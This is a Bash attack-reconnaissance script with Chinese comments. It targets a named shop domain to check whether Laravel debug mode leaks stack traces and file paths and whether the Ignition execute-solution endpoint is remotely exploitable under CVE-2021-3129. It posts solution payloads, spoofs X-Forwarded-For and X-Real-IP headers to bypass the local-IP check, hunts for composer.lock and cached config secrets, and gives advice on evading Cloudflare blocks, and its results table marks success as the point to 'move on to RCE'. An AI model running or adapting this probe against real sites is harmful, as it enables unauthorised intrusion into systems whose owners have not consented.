#!/usr/bin/env bash
# =============================================================================
# Laravel 调试模式情报面 + Ignition 非本地 IP 闸判定
#   1) 任意不存在路由 + Accept: application/json  -> 框架级异常栈 / 绝对路径
#   2) /_ignition/execute-solution 三态 + IP 闸（CVE-2021-3129 是否远程可达）
#
# 用法:
#   bash laravel_debug_json_trace_probe.sh <HOST>
#   bash laravel_debug_json_trace_probe.sh <HOST> <RESOLVE_IP>   # 域名 NXDOMAIN/CF 前置时
# 例:
#   bash laravel_debug_json_trace_probe.sh ultimatcshop.cc 104.21.37.127
#
# 铁律: 零凭据、只读；本机代理/TUN 必须 --noproxy '*'；串行，间隔 >=2s。
# =============================================================================
set -u
HOST="${1:?usage: $0 <HOST> [RESOLVE_IP]}"
RES="${2:-}"
OUT="${OUT:-./laravel_probe_out}"
mkdir -p "$OUT"

UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
C=(curl -sS -k --noproxy '*' -m 30 -A "$UA")
[ -n "$RES" ] && C+=(--resolve "$HOST:443:$RES")
B="https://$HOST"

echo "=== [0] 基线：HTML 404（与 JSON 分支对照）"
RAND="zz$RANDOM$RANDOM"
"${C[@]}" -D "$OUT/ctrl.hdr" -o "$OUT/ctrl.body" \
  -w '  ctrl %{http_code} %{size_download}B %{content_type}\n' "$B/$RAND"
sleep 2

echo
echo "=== [1] 主判据：同一类不存在路由 + Accept: application/json"
"${C[@]}" -H 'Accept: application/json' -D "$OUT/json.hdr" -o "$OUT/json.body" \
  -w '  json %{http_code} %{size_download}B %{content_type}\n' "$B/$RAND"
head -c 700 "$OUT/json.body"; echo
echo "  --- 泄露的 PHP 绝对路径 ---"
grep -oE '/[A-Za-z0-9_./-]+\.php' "$OUT/json.body" 2>/dev/null | sort -u | head -10
echo "  --- 异常类名 ---"
grep -oE '"[a-zA-Z]+":"[A-Za-z0-9_\\\\]+(Exception|Error)"' "$OUT/json.body" 2>/dev/null | head -3
sleep 2

echo
echo "=== [2] 依赖版本（决定 Ignition 分支）"
"${C[@]}" -o "$OUT/composer.lock" -w '  composer.lock %{http_code} %{size_download}B\n' "$B/composer.lock"
if [ -s "$OUT/composer.lock" ]; then
  python3 - "$OUT/composer.lock" <<'PY'
import json,sys
try:
    d=json.load(open(sys.argv[1]))
except Exception as e:
    print("  lock 不可解析:",e); raise SystemExit(0)
for p in sorted(d.get('packages',[]),key=lambda x:x['name']):
    if p['name'].startswith(('laravel/','spatie/','symfony/')):
        print(f"  {p['name']:42s} {p.get('version','')}")
PY
fi
sleep 2

echo
echo "=== [3a] execute-solution 路由存在性（空 JSON -> 422）"
"${C[@]}" -X POST -H 'Content-Type: application/json' -d '{}' \
  -D "$OUT/ig_empty.hdr" -o "$OUT/ig_empty.body" \
  -w '  %{http_code} %{size_download}B\n' "$B/_ignition/execute-solution"
head -c 300 "$OUT/ig_empty.body"; echo
sleep 2

echo
echo "=== [3b] 合法 solution 结构（看是执行还是被 IP 闸挡）"
"${C[@]}" -X POST -H 'Content-Type: application/json' -H 'Accept: application/json' \
  --data-binary '{"solution":"Facade\\Ignition\\Solutions\\MakeViewVariableOptionalSolution","parameters":{"variableName":"artxprobe","viewFile":"/tmp/artx-nonexistent-7f3k"}}' \
  -D "$OUT/ig_sol.hdr" -o "$OUT/ig_sol.body" \
  -w '  %{http_code} %{size_download}B\n' "$B/_ignition/execute-solution"
head -c 500 "$OUT/ig_sol.body"; echo
sleep 2

echo
echo "=== [3c] 单次伪造头验证闸门类型（不要穷举变体）"
"${C[@]}" -X POST -H 'Content-Type: application/json' \
  -H 'X-Forwarded-For: 127.0.0.1' -H 'X-Real-IP: 127.0.0.1' \
  --data-binary '{"solution":"Facade\\Ignition\\Solutions\\MakeViewVariableOptionalSolution","parameters":{"variableName":"artxprobe","viewFile":"/tmp/artx-nonexistent-7f3k"}}' \
  -o "$OUT/ig_xff.body" -w '  %{http_code} %{size_download}B\n' "$B/_ignition/execute-solution"
grep -oE 'CannotExecuteSolutionForNonLocalIp|Solutions cannot be run[^"]*' "$OUT/ig_xff.body" | head -2
sleep 2

echo
echo "=== [4] 边界：配置缓存（拿不到 APP_KEY/DB 口令的判据）"
"${C[@]}" -o /dev/null -w '  bootstrap/cache/config.php %{http_code} %{size_download}B\n' "$B/bootstrap/cache/config.php"
echo "  基线 HTML 404 体积: $(wc -c < "$OUT/ctrl.body")B（若与上面相同 ⇒ 无配置缓存）"

cat <<'EOF'

判读表
  404 + application/json + "file":"/<abs>/vendor/..."   => APP_DEBUG 未关，框架级绝对路径泄露成立
  404 但 body 是 HTML Laravel Not Found 页              => debug=false / 非 Laravel，本条不适用
  422 "The solution field is required."                 => /_ignition/execute-solution 真实注册、到达应用层
  403 CannotExecuteSolutionForNonLocalIp                => 非本地 IP 硬闸，公网不可用（XFF/X-Real-IP 同样 403 ⇒ TrustProxies 未信任外部头）
  200 + 空 body                                          => MakeViewVariableOptionalSolution 提前 return，CVE-2021-3129 未通
  200 + 大页面/文件内容                                   => 真打通，转 RCE（需 RoE 覆盖写）
  同前缀 405 且异常页也 405                              => 反代整段兜到应用，405 无判据价值

失败常见原因
  · 全站 403/502/000         => 出口 IP 被 Cloudflare/边缘封，换节点并 --noproxy 重放，别判阴性
  · 有 403 但 exception 不是 CannotExecuteSolutionForNonLocalIp => 是 WAF/边缘规则，看 body 字面再定
  · 域名 NXDOMAIN            => 用 --resolve 或 hosts 固定到仍存活的边缘 IP，Host/SNI 保持目标域名
EOF